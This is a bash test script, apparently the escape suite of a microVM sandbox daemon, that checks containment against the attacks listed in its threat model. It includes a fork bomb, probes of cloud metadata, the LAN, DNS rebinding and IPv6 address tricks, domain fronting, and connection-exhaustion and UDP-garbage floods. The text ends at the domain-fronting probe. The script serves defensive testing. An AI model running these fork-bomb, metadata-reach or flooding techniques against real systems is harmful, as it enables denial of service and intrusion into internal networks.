#!/usr/bin/env bash
# The escape suite: attacks from docs/threats.md, run against a real host
# agent. Each check is named by the ID that its row gives in the threats
# page's Test column: t1-<slug> for a §1 row, t2-<slug> for a §2 row, and so
# on (D14). Linux with KVM and the internet; runs sandpiperd as root on a
# private state directory and port. The network rows use
# scripts/m2-stub-dns.py as the upstream resolver.
#
# The caller takes the lock that keeps one sandpiperd on the host (#53), and
# runs the script as the user who builds:
#
# Usage: sudo flock /var/tmp/trial-vm.lock sudo -u "$USER" env PATH="$PATH" scripts/m2-escape.sh
# A probe job is one word: its kind and arguments, joined by commas.
# shellcheck disable=SC2054
set -uo pipefail
cd "$(dirname "$0")/.." || exit 1

# The host may have a web proxy set; every curl here goes past it.
web() { curl --noproxy '*' "$@"; }
web -sS --max-time 15 -o /dev/null https://example.com || { echo "no internet: cannot run"; exit 2; }

scripts/m1-image.sh >/dev/null || exit 1
TEMPLATE=node scripts/m1-image.sh >/dev/null || exit 1
cargo build -q --release -p sandpiper-vmm -p sandpiperd -p sandpiper-proxy || exit 1

STATE=$(mktemp -d /var/tmp/sandpiperd-escape.XXXXXX) || exit 1
PORT=17191
URL=http://127.0.0.1:$PORT
D=target/release/sandpiperd
# A global address that only this host has: on a dummy interface.
OWN=11.255.255.254
# Where clouds serve their metadata. Here the dummy interface has it too, so
# that the attack has something to reach.
META=169.254.169.254
LINK=sp-test0
# A far side that sends without end and reads only the hello: a namespace of
# its own, with a global address that only this host has a route to.
FAR=11.255.255.253
FAR_NS=m2-escape-far
FAR_LINK=m2-escape-far
fails=0
daemon=
stub=
far=
canaries=()

check() { # name, expected, actual
  if [ "$2" = "$3" ]; then echo "ok   $1"; else echo "FAIL $1: want [$2] got [$3]"; fails=$((fails + 1)); fi
}
give_up() {
  echo "FAIL $1"
  echo "--- sandpiperd log"; sudo cat "$STATE.log"
  exit 1
}
start() { # listen address, then more sandpiperd flags
  local listen=$1
  shift
  sudo "$D" --state "$STATE" --listen "$listen:$PORT" --allow-weak-host "$@" 2>>"$STATE.log" &
  daemon=$!
  for _ in $(seq 600); do web -fs "$URL/v1/health" >/dev/null && break; sleep 0.1; done
  web -fs "$URL/v1/health" >/dev/null || give_up "sandpiperd does not answer"
  TOKEN=$(sudo cat "$STATE/token")
}
stop() { sudo kill -TERM "$(pgrep -P "$daemon" -x sandpiperd || echo "$daemon")" 2>/dev/null; wait "$daemon" 2>/dev/null; daemon=; }
cleanup() {
  [ -n "$daemon" ] && stop
  [ -n "$stub" ] && kill "$stub" 2>/dev/null
  for c in "${canaries[@]}"; do
    # sudo and, under it, nc
    sudo kill "$c" $(pgrep -P "$c") 2>/dev/null
  done
  # sudo and, under it, python3
  [ -n "$far" ] && sudo kill "$far" $(pgrep -P "$far") 2>/dev/null
  sudo ip link del "$LINK" 2>/dev/null
  # Its route goes with it.
  sudo ip link del "$FAR_LINK" 2>/dev/null
  sudo ip netns del "$FAR_NS" 2>/dev/null
  sudo rm -rf "$STATE" "$STATE.log" "$STATE.bomb" "$STATE.dns" "$STATE.probe.js" "$STATE.pool.json" \
    "$STATE.events" "$STATE.other" "$STATE.listen" "$STATE.hold" "$STATE.stall" \
    "$STATE.loopback" "$STATE.lan" "$STATE.host" "$STATE.metadata"
}
trap cleanup EXIT

# api METHOD PATH [JSON] — prints the body, then the status on its own line.
api() {
  web -s -N -X "$1" -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    ${3:+--data "$3"} -w '\n%{http_code}' "$URL$2"
}
field() { python3 -c "import json,sys; print(json.loads(sys.stdin.read().splitlines()[0])$1)"; }
# The stdout of an exec stream, decoded, then the exit code or end event.
result() {
  python3 -c '
import base64, json, sys
out, end = b"", ""
for line in sys.stdin.read().splitlines()[:-1]:
    if not line: continue
    e = json.loads(line)
    if e["type"] == "exec.stdout": out += base64.b64decode(e["data"])
    if e["type"] == "exec.exited": end = str(e["code"])
    if e["type"] in ("exec.timedout", "exec.failed"): end = e["type"]
print(out.decode(errors="replace").strip() + "|" + end)'
}
BASE='{"template":"base"}'
create() { api POST /v1/machines "${1:-$BASE}"; }
run_in() { api POST "/v1/machines/$1/exec" "$2" | result; }
# sh_in MACHINE SCRIPT [EXEC_LAYER] — runs `sh -c SCRIPT`, with the exec
# layer as its policy when one is given.
sh_in() {
  run_in "$1" "$(python3 -c '
import json, sys
body = {"cmd": ["sh", "-c", sys.argv[1]]}
if sys.argv[2]: body["policy"] = json.loads(sys.argv[2])
print(json.dumps(body))' "$2" "${3:-}")"
}
# try MACHINE COMMAND [EXEC_LAYER] — "works" or "fails", then |0: the exec
# ran, and COMMAND in it worked or failed. An exec that did not run shows
# what ended it instead.
try() { sh_in "$1" "{ $2; } >/dev/null 2>&1 && echo works || echo fails" "${3:-}"; }

sudo install -D -m 0644 target/m1/base.img "$STATE/templates/base.img"
start 127.0.0.1

# t1-fork-bomb: "Fork-bomb inside the guest", Kept inside. Machine A has a
# pids limit of 64. busybox sh has no `:(){ …}` (a syntax error, so it
# would fork nothing), hence `f`. In busybox sh a failed fork ends the
# shell that tried it, so the bomb alone dies in under a second; each of
# its shells first leaves a `sleep 60`, which keeps the limit full until
# the timeout. `exec sleep 60` keeps the exec alive past its 10 s timeout,
# so only the timeout can end it.
A=$(create '{"template":"base","policy":{"resources":{"pids":64}}}' | field '["id"]')
B=$(create | field '["id"]')
api POST "/v1/machines/$A/exec" \
  '{"cmd":["sh","-c","exec 2>&1; f(){ sleep 60 & f|f& }; f; exec sleep 60"],"timeoutMs":10000}' >"$STATE.bomb" &
bomb=$!
sleep 3
check "t1-fork-bomb: the host answers health within 1 s" "200" \
  "$(web -s -o /dev/null --max-time 1 -w '%{http_code}' "$URL/v1/health")"
check "t1-fork-bomb: another machine runs" "ok|0" "$(run_in "$B" '{"cmd":["echo","ok"]}')"
check "t1-fork-bomb:   ...while the bomb runs" "1" "$(kill -0 "$bomb" 2>/dev/null && echo 1 || echo 0)"
wait "$bomb"
out=$(result <"$STATE.bomb")
check "t1-fork-bomb: the pids limit is hit" "1" "$(case $out in *"can't fork"*) echo 1 ;; *) echo 0 ;; esac)"
check "t1-fork-bomb: the exec ends as timed out" "exec.timedout" "${out##*|}"
# The timeout kills the exec's process group. The killed processes may
# still count in pids.current until they are reaped, so look for 5 s.
check "t1-fork-bomb: no process of the bomb is left" "none|0" "$(sh_in "$A" '
own=$(cut -d: -f3 /proc/self/cgroup)
for _ in 1 2 3 4 5; do
  busy=
  for d in /sys/fs/cgroup/sandpiper/workloads/exec-*; do
    [ "/sandpiper/workloads/${d##*/}" = "$own" ] && continue
    [ "$(cat "$d/pids.current" 2>/dev/null || echo 0)" -gt 0 ] && busy="$busy ${d##*/}"
  done
  [ -z "$busy" ] && break
  sleep 1
done
echo "${busy:-none}"')"
check "t1-fork-bomb: then the machine runs again" "ok|0" "$(run_in "$A" '{"cmd":["echo","ok"]}')"
api DELETE "/v1/machines/$A" >/dev/null
api DELETE "/v1/machines/$B" >/dev/null

# t6-exec-spy: "A process in one exec spies on another exec in the same
# machine", Narrowed, not closed. Exec 1 writes /tmp/f and leaves a process
# running; exec 2 denies itself /tmp and cannot read it. That is all
# per-exec narrowing holds: files, through the paths it covers. Both execs
# run as the same uid, so exec 2 can still see and signal exec 1's
# processes, and reach exec 1's view through /proc/<pid>/root (issue #13).
# Work at different trust levels runs in separate machines (§7.2).
M=$(create | field '["id"]')
check "t6-exec-spy: exec 1 writes /tmp/f and leaves a process" "started|0" \
  "$(sh_in "$M" 'echo spy >/tmp/f || exit 1; sleep 30 </dev/null >/dev/null 2>&1 & echo started' \
    '{"fs":{"write":["/tmp"]}}')"
check "t6-exec-spy: exec 2 with /tmp denied cannot list /tmp" "fails|0" \
  "$(try "$M" 'ls /tmp' '{"fs":{"deny":["/tmp"]}}')"
check "t6-exec-spy: exec 2 with /tmp denied cannot read /tmp/f" "fails|0" \
  "$(try "$M" 'cat /tmp/f' '{"fs":{"deny":["/tmp"]}}')"
api DELETE "/v1/machines/$M" >/dev/null

# ---------------------------------------------------------------------------
# The network rows (docs/threats.md §2) and the host failure row of §8. A new
# daemon, with a pool that allows egress, and the stub as its resolver.
stop

status() { tail -n1; }
# events MACHINE — the log so far, one event a line.
events() { web -s --max-time 2 -H "Authorization: Bearer $TOKEN" "$URL/v1/events?machine=$1&from=1"; }
# read_events MACHINE — keeps the log for `ev`, after the events had time to
# be written. net.dropped is read every second.
read_events() { sleep 2; events "$1" >"$STATE.events"; }
# ev KEY=VALUE... — how many of the events that were read have all of these.
ev() {
  python3 -I -c '
import json, sys
want = dict(a.split("=", 1) for a in sys.argv[2:])
events = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
print(sum(all(str(e.get(k)) == v for k, v in want.items()) for e in events))' "$STATE.events" "$@"
}
# 1 if there is such an event.
seen() { [ "$(ev "$@")" -ge 1 ] && echo 1 || echo 0; }
denied() { seen type=net.denied "host=$1" "reason=$2"; }
literal() { seen type=net.denied "address=$1" "port=$2" reason=literal-address; }
# The stdout of an exec stream.
output() {
  python3 -I -c '
import base64, json, sys
out = b""
for line in sys.stdin.read().splitlines():
    if not line.startswith("{"): continue
    e = json.loads(line)
    if e.get("type") == "exec.stdout": out += base64.b64decode(e["data"])
print(out.decode(errors="replace").strip())'
}
probe_body() {
  python3 -I -c '
import json, sys
print(json.dumps({"cmd": ["node", "/work/probe.js", *sys.argv[1:]]}))' "$@"
}
# probe MACHINE JOB... — runs the jobs side by side in the machine. Prints one
# "JOB = RESULT" line a job. A machine runs one exec at a time.
probe() {
  local m=$1
  shift
  api POST "/v1/machines/$m/exec" "$(probe_body "$@")" | output
}
# probe_start MACHINE FILE JOB — the same, in the background, with the exec
# stream in FILE. Returns when the job has said that it is ready; $! is then
# the process to wait for.
probe_start() {
  local m=$1 file=$2
  shift 2
  api POST "/v1/machines/$m/exec" "$(probe_body "$@")" >"$file" &
  for _ in $(seq 300); do
    grep -q '"exec.stdout"' "$file" 2>/dev/null && return
    sleep 0.1
  done
  give_up "$1 did not become ready"
}
# unanswered OUTPUT JOB... — the jobs that did not end as "connected": open,
# and nothing came back.
unanswered() {
  local out=$1 bad='' job result
  shift
  for job; do
    result=$(echo "$out" | of "$job")
    [ "$result" = connected ] || bad="$bad $job=$result"
  done
  echo "$bad"
}
# The result of one JOB in the output of `probe`.
of() { grep -F -- "$1 = " | head -n1 | sed 's/.* = //'; }
# new_machine — an allowlist machine with the probe in it. Prints its id.
new_machine() {
  local id
  id=$(api POST /v1/machines \
    "{\"template\":\"node\",\"policy\":{\"net\":{\"egress\":\"allowlist\",\"allow\":$allow_rules}}}" |
    field '["id"]') || return 1
  api POST "/v1/machines/$id/exec" "$(python3 -I -c '
import json, sys
print(json.dumps({"cmd": ["sh", "-c", "cat >/work/probe.js"], "stdin": open(sys.argv[1]).read()}))' \
    "$STATE.probe.js")" >/dev/null
  echo "$id"
}
start_stub() {
  if [ -n "$stub" ]; then kill "$stub" 2>/dev/null; wait "$stub" 2>/dev/null; fi
  python3 -I scripts/m2-stub-dns.py --log "$STATE.dns" "${answers[@]}" &
  stub=$!
  for _ in $(seq 50); do
    [ "$(dig +short +time=1 +tries=1 @127.0.0.1 -p 5354 zero.test.example)" = 0.0.0.0 ] && break
    sleep 0.1
  done
  kill -0 "$stub" 2>/dev/null || give_up "the stub resolver did not start"
}
proxy_pid() { pgrep -P "$(pgrep -f "^$D --state $STATE ")" -f sandpiper-proxy; }

cat >"$STATE.probe.js" <<'EOF'
// node probe.js JOB... — each JOB is a kind and its arguments, joined by
// commas. Prints "JOB = RESULT" for each, as it ends. The proxy accepts every
// TCP connection before it judges it, so "connected" alone says little: the
// event log says what the host did.
const net = require('net'), tls = require('tls'), https = require('https');
const dns = require('dns'), dgram = require('dgram'), fs = require('fs');
const crypto = require('crypto'), { execFile } = require('child_process');
const { Duplex } = require('stream');
const WAIT = 12000;
const address = (name) => dns.promises.lookup(name, { family: 4 }).then((a) => a.address);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const get = (host) => new Promise((done) => {
  const req = https.get({ host, path: '/', agent: false, timeout: WAIT }, (res) => {
    done(String(res.statusCode));
    res.destroy();
  });
  req.on('timeout', () => req.destroy(new Error('timeout')));
  req.on('error', (e) => done(e.code || e.message));
});

// Waits for a connection to end. The proxy accepts before it decides, so an
// open connection says nothing. "answered" says that the far side sent a byte,
// "connected" that the connection opened and none came.
const ended = (socket, onOpen) => new Promise((done) => {
  let open = false, answered = false, code = '';
  socket.on('connect', () => { open = true; onOpen(socket); });
  socket.on('error', (e) => { code = e.code; });
  socket.on('data', () => { answered = true; socket.destroy(); });
  socket.setTimeout(WAIT, () => socket.destroy());
  socket.on('close', () => done(answered ? 'answered' : open ? 'connected' : code || 'closed'));
});

// Starts a TLS handshake on raw. The bytes go through a stream of its own, so
// that `ended` sees each one that comes back, a TLS alert too.
const handshake = (raw, servername) => {
  const through = new Duplex({ read() {}, write: (c, e, cb) => raw.write(c, cb) });
  raw.on('data', (d) => through.push(d));
  tls.connect({ socket: through, rejectUnauthorized: false, ...(servername && { servername }) })
    .on('error', () => {});
};

const jobs = {
  get,
  // One after another in one process, so that the start of node is in no
  // time: three GETs of `name`, then a connection to `refused`, which the proxy
  // refuses. The first time is that of the fastest GET, so that one pause of
  // the guest does not count; a proxy that holds them up slows all three.
  inturn: async (name, refused) => {
    const under = (ms) => ms < 2000 ? 'under 2 s' : `in ${ms} ms`;
    const timed = async (job) => {
      const start = Date.now();
      return [await job(), Date.now() - start];
    };
    const gets = [];
    for (let i = 0; i < 3; i++) gets.push(await timed(() => get(name)));
    const [result, took] = await timed(() => jobs.tls(refused));
    const fastest = Math.min(...gets.map(([, ms]) => ms));
    return `${gets.map(([status]) => status).join(' ')} ${under(fastest)}; ${result} ${under(took)}`;
  },
  tcp: (host, port) => ended(net.connect({ host, port: Number(port) }),
    (s) => s.write('SANDPIPER-CANARY')),
  plain: async (name, port) => ended(net.connect({ host: await address(name), port: Number(port) }),
    (s) => s.write('GET / HTTP/1.0\r\n\r\n')),
  // With no sni argument the name; with an empty one none at all.
  tls: async (name, port = 443, sni = name) => ended(
    net.connect({ host: await address(name), port: Number(port) }), (s) => handshake(s, sni)),
  // The tcp and plain jobs against a server in the guest that sends a byte:
  // the proxy serves no plain connection, so only this shows their answer.
  selftest: () => new Promise((done) => {
    const server = net.createServer((s) => { s.on('error', () => {}); s.end('x'); });
    server.listen(0, '127.0.0.1', async () => {
      const port = server.address().port;
      const results = [await jobs.tcp('127.0.0.1', port), await jobs.plain('127.0.0.1', port)];
      server.close();
      done(results.join(' '));
    });
  }),
  // TLS to `name`, then an HTTP request for `other`. The first line of the answer.
  fronted: async (name, other) => {
    const host = await address(name);
    return new Promise((done) => {
      let data = '';
      const s = tls.connect({ host, port: 443, servername: name, rejectUnauthorized: false },
        () => s.write(`GET / HTTP/1.1\r\nHost: ${other}\r\nConnection: close\r\n\r\n`));
      s.on('data', (d) => { data += d; });
      s.on('error', (e) => done(e.code));
      s.setTimeout(WAIT, () => s.destroy());
      s.on('close', () => done(data.split('\r\n')[0]));
    });
  },
  lookup: (name) => dns.promises.lookup(name, { all: true })
    .then((a) => 'address ' + a.length, (e) => e.code),
  txt: (name) => dns.promises.resolveTxt(name).then((a) => 'records ' + a.length, (e) => e.code),
  udp: (host, port) => new Promise((done) => {
    const s = dgram.createSocket(host.includes(':') ? 'udp6' : 'udp4');
    let timer;
    const end = (result) => { clearTimeout(timer); s.close(); done(result); };
    timer = setTimeout(() => end('nothing'), 1500);
    s.on('message', () => end('reply'));
    s.send('x', Number(port), host, (e) => { if (e) end('nothing'); });
  }),
  resolver: async (server, name) => {
    const r = new dns.promises.Resolver({ timeout: 1000, tries: 1 });
    r.setServers([server]);
    return r.resolve4(name).then(() => 'reply', () => 'nothing');
  },
  ping: (host) => new Promise((done) => {
    execFile('ping', ['-c', '1', '-W', '2', host], (e) =>
      done(!e ? 'reply' : e.code === 'ENOENT' ? 'no ping program' : 'no reply'));
  }),
  // Says "listening", listens for `ms`, and connects to itself once, so that
  // a count of one says both that the listener hears and that no one else was
  // heard.
  listen: (port, ms) => new Promise((done) => {
    let heard = 0;
    const server = net.createServer((s) => { heard++; s.destroy(); });
    server.listen(Number(port), '0.0.0.0', () => {
      const own = net.connect(Number(port), '127.0.0.1', () => console.log('listening'));
      own.on('error', () => {});
      own.resume();
      setTimeout(() => { server.close(); done(`heard ${heard}`); }, Number(ms));
    });
  }),
  // Opens `count` connections that send a ClientHello a byte at a time, and
  // says "holding" while the proxy still has them.
  hold: async (name, count) => {
    const host = await address(name);
    // A record header and the start of a ClientHello with far more to come.
    const start = Buffer.from([22, 3, 1, 0x3e, 0x80, 1, 0, 0x3e, 0x7c, 3, 3]);
    let left = Number(count);
    setTimeout(() => console.log('holding'), 500);
    await new Promise((done) => {
      for (let i = 0; i < Number(count); i++) {
        const s = net.connect({ host, port: 443 });
        let timer;
        s.on('connect', () => {
          s.write(start);
          timer = setInterval(() => s.write(Buffer.from([0])), 500);
        });
        s.on('error', () => {});
        s.resume();
        s.setTimeout(WAIT, () => s.destroy());
        s.on('close', () => {
          clearInterval(timer);
          if (--left === 0) done();
        });
      }
    });
    return 'all closed';
  },
  // Opens `count` connections that send without end and read nothing. Says
  // "stalled" when no byte has moved on any of them for 2 s, and holds them for
  // `ms` more. Then, how many are still open.
  stall: async (name, count, ms) => {
    const host = await address(name), junk = Buffer.alloc(65536);
    // One hello for all: the far side never answers it.
    const hello = await new Promise((done) => {
      const once = new Duplex({ read() {}, write: (c, e, cb) => { done(c); cb(); } });
      tls.connect({ socket: once, servername: name }).on('error', () => {});
    });
    let open = 0, moved = Date.now();
    const sockets = Array.from({ length: Number(count) }, () => {
      // With no 'data' listener, node stops reading after its first buffer.
      const s = net.connect({ host, port: 443 }, () => { open++; s.write(hello); more(); });
      const more = () => { moved = Date.now(); while (s.write(junk)); };
      s.on('drain', more);
      s.on('error', () => {});
      s.on('close', () => { open--; });
      return s;
    });
    while (Date.now() - moved < 2000) await sleep(100);
    console.log('stalled');
    await sleep(Number(ms));
    const left = open;
    sockets.forEach((s) => s.destroy());
    return `${left} open`;
  },
  // `count` packets of random bytes to the resolver.
  garbage: async (server, count) => {
    const s = dgram.createSocket('udp4');
    for (let i = 0; i < Number(count); i++) {
      s.send(crypto.randomBytes(crypto.randomInt(1, 513)), 53, server, () => {});
      if (i % 50 === 49) await sleep(10);
    }
    await sleep(500);
    s.close();
    return 'sent';
  },
};

for (const job of process.argv.slice(2)) {
  const [kind, ...args] = job.split(',');
  jobs[kind](...args).catch((e) => e.code || e.message)
    .then((result) => console.log(`${job} = ${result}`));
}
EOF

LAN=$(ip -4 route get 1.1.1.1 | grep -o 'src [0-9.]*' | cut -d' ' -f2)
[ -n "$LAN" ] || give_up "no LAN address"
PUBLIC=$(dig +short +time=3 +tries=3 myip.opendns.com @208.67.222.222 | grep -m1 -x '[0-9.]*')
[ -n "$PUBLIC" ] || give_up "cannot learn this site's public address: t2-hairpin cannot run"

sudo ip link del "$LINK" 2>/dev/null
sudo ip link add "$LINK" type dummy && sudo ip addr add "$OWN/32" dev "$LINK" &&
  sudo ip addr add "$META/32" dev "$LINK" && sudo ip link set "$LINK" up || give_up "cannot add $LINK"

sudo ip link del "$FAR_LINK" 2>/dev/null
sudo ip netns del "$FAR_NS" 2>/dev/null
# The addresses of the link are from a block for documentation.
sudo ip netns add "$FAR_NS" &&
  sudo ip link add "$FAR_LINK" type veth peer name far netns "$FAR_NS" &&
  sudo ip addr add 198.51.100.1/30 dev "$FAR_LINK" && sudo ip link set "$FAR_LINK" up &&
  sudo ip -n "$FAR_NS" addr add 198.51.100.2/30 dev far && sudo ip -n "$FAR_NS" link set far up &&
  sudo ip -n "$FAR_NS" link set lo up && sudo ip -n "$FAR_NS" addr add "$FAR/32" dev lo &&
  sudo ip route add "$FAR/32" via 198.51.100.2 || give_up "cannot make the far side"
sudo ip netns exec "$FAR_NS" python3 -I -c '
import socket, sys, threading
def serve(connection):
    try:
        connection.recv(65536)
        while True:
            connection.sendall(bytes(65536))
    except OSError:
        pass
server = socket.create_server((sys.argv[1], 443), backlog=256)
while True:
    threading.Thread(target=serve, args=(server.accept()[0],), daemon=True).start()' "$FAR" &
far=$!

answers=(--answer "own.test.example=$OWN" --answer "lan.test.example=$LAN"
  --answer "public.test.example=$PUBLIC" --answer azure.test.example=168.63.129.16
  --answer peer.test.example=100.64.0.2 --answer "far.test.example=$FAR")
: >"$STATE.dns"
start_stub

# The daemon's API port is allowed for the test names too, so that only the
# address rule stands between a machine and the API.
allow_rules="[{\"host\":\"example.com\"},{\"host\":\"*.test.example\"},{\"host\":\"*.test.example\",\"port\":$PORT}]"
sudo install -D -m 0644 target/m1/node.img "$STATE/templates/node.img"
echo "{\"net\":{\"allow\":$allow_rules}}" | sudo tee "$STATE/templates/node.policy.json" >/dev/null
cat >"$STATE.pool.json" <<EOF
{
  "fs": { "read": ["/"], "write": ["/work"], "deny": [] },
  "net": { "egress": "allowlist", "allow": $allow_rules, "expose": false },
  "secrets": [],
  "resources": { "cpus": 1, "memoryMb": 512, "diskMb": 4096, "pids": 1024 },
  "time": { "idleMs": 900000, "maxMs": 14400000, "execMaxMs": 3600000 }
}
EOF
# On every address of the host, so that the API is there to reach on the LAN.
start 0.0.0.0 --pool-policy "$STATE.pool.json" --resolver 127.0.0.1:5354 --public-address auto
for _ in $(seq 600); do
  [ "$(web -s "$URL/v1/health" | field '["egress"]["publicAddress"]')" = known ] && break
  sleep 0.1
done
[ "$(web -s "$URL/v1/health" | field '["egress"]["publicAddress"]')" = known ] ||
  give_up "sandpiperd did not learn the public address"

M=$(new_machine) || give_up "no machine"
B=$(new_machine) || give_up "no second machine"

# A canary for each place a machine might try to reach. Port 443, so that a
# name that leads there passes every rule but the address one. Each one answers.
targets=("127.0.0.1 loopback t2-rebinding" "$LAN lan t2-lan" "$OWN host t2-lan" "$META metadata t2-metadata")
for t in "${targets[@]}"; do
  read -r addr name _ <<<"$t"
  # shellcheck disable=SC2024 # the file is in a directory of this user
  echo canary | sudo timeout 900 nc -l "$addr" 443 >"$STATE.$name" &
  canaries+=($!)
done

# First, that a machine can connect, and that the probe can tell an answer
# from none: each refused job below wants "connected", open and no answer.
out=$(probe "$M" get,example.com tls,example.com selftest)
check "an allowed name connects, so a refusal is the walls at work" "200" \
  "$(echo "$out" | of get,example.com)"
check "the probe says answered for an allowed TLS connection" "answered" "$(echo "$out" | of tls,example.com)"
check "  ...and for plain TCP, against a server in the guest" "answered answered" "$(echo "$out" | of selftest)"

# t2-lan: "Reach the LAN, the host or another machine", Blocked, except the
# hairpin path below. The other machine, B, listens; every machine has the
# same addresses, so A tries the gateway, the LAN and the guest address.
probe_start "$B" "$STATE.listen" listen,8443,30000
listener=$!
jobs=("tcp,$LAN,443" "tcp,$OWN,443" tcp,100.64.0.1,443 tcp,100.64.0.1,8443 "tcp,$LAN,8443"
  tls,lan.test.example tls,own.test.example tls,peer.test.example)
out=$(probe "$M" "${jobs[@]}")
check "t2-lan: the other machine listened all through the attempts" "1" \
  "$(kill -0 "$listener" 2>/dev/null && echo 1 || echo 0)"
wait "$listener"
read_events "$M"
check "t2-lan: none of these connections was answered" "" "$(unanswered "$out" "${jobs[@]}")"
check "t2-lan: a connect to the LAN address is refused" "1" "$(literal "$LAN" 443)"
check "t2-lan: a name for the LAN address is refused" "1" "$(denied lan.test.example address-not-global)"
check "t2-lan: a connect to a global address of the host is refused" "1" "$(literal "$OWN" 443)"
check "t2-lan: a name for it is refused" "1" "$(denied own.test.example address-denied)"
check "t2-lan: a connect to the gateway is refused" "1" "$(literal 100.64.0.1 443)"
check "t2-lan: a name for a guest address is refused" "1" "$(denied peer.test.example address-not-global)"
check "t2-lan: another machine's listener heard only itself" "heard 1" \
  "$(output <"$STATE.listen" | of listen,8443,30000)"

# t2-metadata: "Reach cloud metadata (169.254.169.254 and similar)", Blocked.
jobs=("tcp,$META,443" "tcp,$META,80" tls,meta.test.example tls,azure.test.example)
out=$(probe "$M" "${jobs[@]}" tcp,fd00:ec2::254,80)
read_events "$M"
check "t2-metadata: none of these connections was answered" "" "$(unanswered "$out" "${jobs[@]}")"
check "t2-metadata: a connect to port 443 is refused" "1" "$(literal "$META" 443)"
check "t2-metadata: a connect to port 80 is refused" "1" "$(literal "$META" 80)"
check "t2-metadata: a name for it is refused" "1" "$(denied meta.test.example address-not-global)"
check "t2-metadata: a name for Azure's platform address is refused" "1" \
  "$(denied azure.test.example address-denied)"
check "t2-metadata: the IPv6 metadata address does not connect" "ENETUNREACH" \
  "$(echo "$out" | of tcp,fd00:ec2::254,80)"

# t2-rebinding: "DNS rebinding: a name that resolves to a private address",
# Blocked. A new stub gives the real address once, then loopback.
start_stub
first=$(probe "$M" tls,rebind.test.example)
second=$(probe "$M" tls,rebind.test.example)
read_events "$M"
check "t2-rebinding: the first connect is answered" "answered" \
  "$(echo "$first" | of tls,rebind.test.example)"
check "t2-rebinding: the second is not" "" "$(unanswered "$second" tls,rebind.test.example)"
check "t2-rebinding: the first connect is allowed, to a global address" "1" "$(python3 -I -c '
import ipaddress, json, sys
found = [e["address"] for e in map(json.loads, open(sys.argv[1]))
         if e["type"] == "net.allowed" and e["host"] == "rebind.test.example"]
print(int(len(found) == 1 and ipaddress.ip_address(found[0]).is_global))' "$STATE.events")"
check "t2-rebinding: the second is refused, now that the name gives loopback" "1" \
  "$(ev type=net.denied host=rebind.test.example reason=address-not-global address=127.0.0.1)"

# t2-ipv6-forms: "Hide a private address inside an IPv6 form (NAT64,
# IPv4-mapped, 6to4, Teredo)", Blocked. Each form holds the LAN address. The
# proxy also asks only for A records and connects on IPv4 only.
read -r nat64 sixto4 teredo <<<"$(python3 -I -c '
import ipaddress, sys
v4 = int(ipaddress.IPv4Address(sys.argv[1]))
for n in ((0x64ff9b << 96) | v4,
          (0x2002 << 112) | (v4 << 80),
          (0x20010000 << 96) | (0x4136e378 << 64) | (0x800063bf << 32) | (v4 ^ 0xffffffff)):
    print(ipaddress.IPv6Address(n), end=" ")' "$LAN")"
out=$(probe "$M" "tcp,::ffff:$LAN,8444" "tcp,$nat64,443" "tcp,$sixto4,443" "tcp,$teredo,443")
read_events "$M"
check "t2-ipv6-forms: IPv4-mapped is the IPv4 address, and refused" "1" "$(literal "$LAN" 8444)"
for form in "NAT64 $nat64" "6to4 $sixto4" "Teredo $teredo"; do
  read -r name addr <<<"$form"
  check "t2-ipv6-forms: $name does not connect" "ENETUNREACH" "$(echo "$out" | of "tcp,$addr,443")"
done

# t2-hairpin: "Reach the LAN through the site's own public IP (hairpin NAT on
# a home router)", Narrowed, not closed. The host keeps its public address on
# the deny list; between a change of the address and the next lookup, the path
# may be open. This checks the address as it is now.
out=$(probe "$M" "tcp,$PUBLIC,443" tls,public.test.example)
read_events "$M"
check "t2-hairpin: the connect to the public address is not answered" "connected" \
  "$(echo "$out" | of "tcp,$PUBLIC,443")"
check "t2-hairpin: nor the name for it" "" "$(unanswered "$out" tls,public.test.example)"
check "t2-hairpin: a connect to the public address is refused" "1" "$(literal "$PUBLIC" 443)"
check "t2-hairpin: a name for it is refused: it is on the deny list" "1" \
  "$(denied public.test.example address-denied)"

# t2-platform-api: "Reach the platform's own API or edge proxy", Blocked. M2
# has no edge proxy; the API is the daemon's own.
check "t2-platform-api: the host itself reaches the API on the LAN address" "200" \
  "$(web -s -o /dev/null --max-time 2 -w '%{http_code}' "http://$LAN:$PORT/v1/health")"
jobs=("plain,$LAN,$PORT" "tls,loop.test.example,$PORT" "tls,lan.test.example,$PORT"
  "tls,own.test.example,$PORT")
out=$(probe "$M" "${jobs[@]}")
read_events "$M"
check "t2-platform-api: the API answered none of these connections" "" "$(unanswered "$out" "${jobs[@]}")"
check "t2-platform-api: a connect to the API on the LAN address is refused" "1" "$(literal "$LAN" "$PORT")"
check "t2-platform-api: a name for loopback, on the API's port, is refused" "1" \
  "$(seen type=net.denied host=loop.test.example "port=$PORT" reason=address-not-global)"
check "t2-platform-api: a name for the LAN address is refused" "1" \
  "$(seen type=net.denied host=lan.test.example "port=$PORT" reason=address-not-global)"
check "t2-platform-api: a name for a global address of the host is refused" "1" \
  "$(seen type=net.denied host=own.test.example "port=$PORT" reason=address-denied)"
check "t2-platform-api: nothing was allowed to the API's port" "0" "$(ev type=net.allowed "port=$PORT")"

# t2-not-on-allowlist: "Connect directly to a host that is not on the
# allowlist", Blocked. By name, by address, by a made-up address that no name
# has, by another port, and by another name in the hello.
jobs=(tls,1.1.1.1,443, tcp,198.19.0.77,443 plain,example.com,80 tls,example.com,443,www.iana.org)
out=$(probe "$M" lookup,blocked.example.org "${jobs[@]}")
read_events "$M"
check "t2-not-on-allowlist: none of these connections was answered" "" "$(unanswered "$out" "${jobs[@]}")"
check "t2-not-on-allowlist: the name gets no address" "ENOTFOUND" \
  "$(echo "$out" | of lookup,blocked.example.org)"
check "  ...with a net.denied event" "1" "$(denied blocked.example.org name-not-allowed)"
check "t2-not-on-allowlist: a literal address is refused" "1" "$(literal 1.1.1.1 443)"
check "t2-not-on-allowlist: a made-up address that no name has is refused" "1" "$(literal 198.19.0.77 443)"
check "t2-not-on-allowlist: port 80 of an allowed name is refused" "1" \
  "$(denied example.com port-not-allowed)"
check "t2-not-on-allowlist: another name in the hello is refused" "1" "$(denied example.com sni-mismatch)"

# t2-fronting: "Domain fronting: an allowed name in SNI, another site behind
# the same CDN", Narrowed, not closed. The stated limit: an opaque rule claims
# only "connections to this SNI". The name in the hello must match (checked
# above); the HTTP Host inside TLS is not seen, and so passes.
result=$(probe "$M" fronted,example.com,www.iana.org | of fronted,example.com,www.iana.org)
